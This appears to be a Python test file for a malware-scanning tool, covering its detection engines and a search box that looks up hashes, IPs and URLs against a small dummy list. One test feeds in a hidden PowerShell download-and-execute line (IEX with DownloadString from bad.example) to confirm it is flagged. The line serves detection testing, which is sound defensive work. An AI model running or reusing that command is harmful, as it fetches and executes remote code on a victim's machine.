"""The engine panel and the search box."""
import sys
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent.parent))
import links  # noqa: E402
import malpeel  # noqa: E402

DB = {"hashes": {"a" * 32: ["Test malware", "a lab", ""], "b" * 32: ["", "", "", ""], "d" * 32: ["Vulnerable driver x", "LOLDrivers", "", "driver"]}, "addresses": {"192.0.2.9": "test server"}}


def test_every_check_has_an_engine():
    covered = {c for e in malpeel.ENGINES for c in e[3]}
    assert {k for k, _ in malpeel.CHECKS} - covered == {"archive"}          # opening an archive isn't a detection of its own


def test_a_bad_script_is_flagged_and_a_plain_file_is_not():
    bad = malpeel.analyze(b'powershell -w hidden -enc aQBlAHgA; IEX (New-Object Net.WebClient).DownloadString("http://bad.example/a")', "a.ps1")["engines"]
    assert any(e["key"] == "reader" and e["state"] == "bad" for e in bad)
    good = malpeel.analyze(b"hello, this is a shopping list", "a.txt")["engines"]
    assert not [e for e in good if e["state"] in ("bad", "warn")] and [e for e in good if e["state"] == "clear"]


def test_search_box():
    assert links.lookup("A" * 64, DB)["verdict"] == "KNOWN MALWARE"
    assert links.lookup("b" * 32, DB)["verdict"] == "KNOWN MALWARE"
    assert links.lookup("a" * 32 + "0" * 8, DB)["verdict"] == "KNOWN MALWARE"
    assert links.lookup("d" * 64, DB)["verdict"] == "SUSPICIOUS"
    assert links.lookup("c" * 64, DB)["verdict"] == "NOT ON THE LISTS"
    assert links.lookup("192.0.2[.]9", DB)["verdict"] == "HIGHLY SUSPICIOUS"
    assert links.lookup("8.8.8.8", DB)["verdict"] == "NOT ON THE LISTS"
    assert links.lookup("https://example.com/", DB)["verdict"] == "NOTHING OBVIOUS"
